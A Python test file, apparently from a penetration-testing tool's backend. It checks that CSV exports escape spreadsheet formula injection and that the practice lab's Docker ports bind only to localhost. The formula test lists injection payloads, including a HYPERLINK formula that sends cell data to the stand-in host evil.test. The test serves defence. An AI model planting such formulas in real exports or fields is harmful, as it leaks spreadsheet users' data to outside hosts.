"""Exports, sample imports, and the practice lab's ports. Run: python tests/test_exec_exports.py (from backend/)."""
import csv
import io
import os
import re
import sys

os.environ["RTC_DB"] = ":memory:"   # importing app opens its DB; keep it off disk
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import app  # noqa: E402
import db  # noqa: E402

TARGETS = os.path.join(app.WEBDIR, "..", "targets")


def _eng():
    return db.create_engagement(app.conn, "lab", ["10.0.0.5"])


def check_csv_has_no_formulas():
    """The title of a scanned page ends up in findings.csv, and a spreadsheet runs a cell that starts with "="."""
    eid = _eng()
    evil = ['=HYPERLINK("http://evil.test/?"&A1,"x")', "+1+1", "-1+1", "@SUM(1)", "\t=1+1", "\r=1+1"]
    for text in (*evil, "Admin panel, v=2", None):
        db.add_finding(app.conn, eid, "httpx", {"name": text, "severity": "info", "host": text, "matched_at": text})
    rows = list(csv.DictReader(io.StringIO(app.export_csv(eid).body.decode(), newline="")))
    cells = [r[k] for r in rows for k in ("finding", "host", "detail")]
    assert len(rows) == 8 and not any(c[:1] in ("=", "+", "-", "@", "\t", "\r") for c in cells), cells
    assert "'" + evil[0] in cells and "Admin panel, v=2" in cells and "" in cells


def check_sample_import_is_on_the_timeline():
    """The demo data looks like a real import, so the evidence log has to say that it is not one."""
    for kind in app._INGEST:
        eid = _eng()
        app.ingest_ad(eid, app.IngestReq(kind=kind, source="sample"))
        assert any("(sample)" in e["message"] and kind in e["message"] for e in db.get_timeline(app.conn, eid)), kind
    eid = _eng()
    app.ingest_ad(eid, app.IngestReq(kind="openapi", content='{"paths": {}}'))
    assert not any("sample" in e["message"] for e in db.get_timeline(app.conn, eid))


def check_public_counts():
    assert len(app.runner.TOOLS) == 24 and len(app._INGEST) == len(app._SAMPLE_FILE) == 17


def check_lab_is_not_on_the_network():
    """Docker publishes "8080:80" on every interface and past the host's firewall."""
    with open(os.path.join(TARGETS, "docker-compose.yml"), encoding="utf-8") as f:
        text = "\n".join(line.split("#")[0] for line in f.read().splitlines())
    ports = re.findall(r"ports:\s*\[(.*?)\]", text)
    assert len(ports) == text.count("ports:") == 3, ports
    for entry in (e.strip().strip("\"'") for p in ports for e in p.split(",")):
        assert entry.startswith("127.0.0.1:"), entry
    assert not re.search(r"network_mode|privileged|docker\.sock|cap_add", text)


if __name__ == "__main__":
    for name, fn in list(globals().items()):
        if name.startswith("check_"):
            fn()
    print("test_exec_exports: all passed")
